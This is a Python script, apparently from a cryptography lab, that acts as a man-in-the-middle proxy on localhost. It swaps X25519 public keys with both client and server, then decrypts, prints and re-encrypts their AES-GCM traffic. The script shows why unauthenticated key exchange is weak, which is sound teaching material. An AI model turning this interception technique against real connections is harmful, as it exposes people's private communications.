
import os
import socket

from cryptography.exceptions import InvalidTag
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import (
    X25519PrivateKey,
    X25519PublicKey,
)
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

from framing import recv_frame, send_frame

HOST = "127.0.0.1"
SERVER_PORT = 5000
MITM_PORT = 5001


def derive_key(shared_secret):
    return HKDF(
        algorithm=hashes.SHA256(),
        length=32,
        salt=None,
        info=b"stage4-x25519-aesgcm",
    ).derive(shared_secret)


def public_bytes(private_key):
    return private_key.public_key().public_bytes(
        encoding=serialization.Encoding.Raw,
        format=serialization.PublicFormat.Raw,
    )


def main():
    proxy = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    proxy.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    proxy.bind((HOST, MITM_PORT))
    proxy.listen(1)

    print(f"[MITM] Listening on {HOST}:{MITM_PORT}")

    client_conn = None
    server_conn = None

    try:
        client_conn, client_addr = proxy.accept()
        print(f"[MITM] Client connected: {client_addr}")

        # Connect to the real server
        server_conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_conn.connect((HOST, SERVER_PORT))
        print("[MITM] Connected to real server.")

        # Receive the real server's public key
        server_public_bytes = recv_frame(server_conn)

        if len(server_public_bytes) != 32:
            raise ValueError("Invalid server public key length")

        server_public = X25519PublicKey.from_public_bytes(
            server_public_bytes
        )

        # Generate MITM key pair for the client-facing connection
        mitm_server_private = X25519PrivateKey.generate()
        mitm_server_public = public_bytes(mitm_server_private)

        # Pretend to be the server to the client
        send_frame(client_conn, mitm_server_public)
        print("[MITM] Sent its public key to client.")

        # Receive client's public key
        client_public_bytes = recv_frame(client_conn)

        if len(client_public_bytes) != 32:
            raise ValueError("Invalid client public key length")

        client_public = X25519PublicKey.from_public_bytes(
            client_public_bytes
        )

        # Generate MITM key pair for the server-facing connection
        mitm_client_private = X25519PrivateKey.generate()
        mitm_client_public = public_bytes(mitm_client_private)

        # Pretend to be the client to the real server
        send_frame(server_conn, mitm_client_public)
        print("[MITM] Sent its public key to real server.")

        # Derive two different session keys
        client_shared = mitm_server_private.exchange(client_public)
        client_key = derive_key(client_shared)

        server_shared = mitm_client_private.exchange(server_public)
        server_key = derive_key(server_shared)

        del mitm_server_private, mitm_client_private
        del client_shared, server_shared

        client_aes = AESGCM(client_key)
        server_aes = AESGCM(server_key)

        print("[MITM] Client-side session key derived.")
        print("[MITM] Server-side session key derived.")
        print("[MITM] MITM attack is active.")

        # Relay messages and decrypt them in both directions
        while True:
            # Receive and decrypt client message
            client_frame = recv_frame(client_conn)

            if len(client_frame) < 28:
                raise ValueError("Invalid client encrypted frame")

            client_nonce = client_frame[:12]
            client_ciphertext = client_frame[12:]

            plaintext = client_aes.decrypt(
                client_nonce,
                client_ciphertext,
                None,
            )

            print("[MITM READ - Client]:", plaintext.decode("utf-8"))

            # Re-encrypt message using the server-side key
            server_nonce = os.urandom(12)
            encrypted_for_server = server_aes.encrypt(
                server_nonce,
                plaintext,
                None,
            )

            send_frame(
                server_conn,
                server_nonce + encrypted_for_server,
            )

            # Receive and decrypt server reply
            server_frame = recv_frame(server_conn)

            if len(server_frame) < 28:
                raise ValueError("Invalid server encrypted frame")

            server_nonce = server_frame[:12]
            server_ciphertext = server_frame[12:]

            server_plaintext = server_aes.decrypt(
                server_nonce,
                server_ciphertext,
                None,
            )

            print(
                "[MITM READ - Server]:",
                server_plaintext.decode("utf-8"),
            )

            # Re-encrypt reply using the client-side key
            client_nonce = os.urandom(12)
            encrypted_for_client = client_aes.encrypt(
                client_nonce,
                server_plaintext,
                None,
            )

            send_frame(
                client_conn,
                client_nonce + encrypted_for_client,
            )

    except (ConnectionError, OSError, ValueError, InvalidTag) as error:
        print(f"[MITM] Connection ended: {error}")

    finally:
        if client_conn:
            client_conn.close()

        if server_conn:
            server_conn.close()

        proxy.close()
        print("[MITM] Proxy stopped.")


if __name__ == "__main__":
    main()
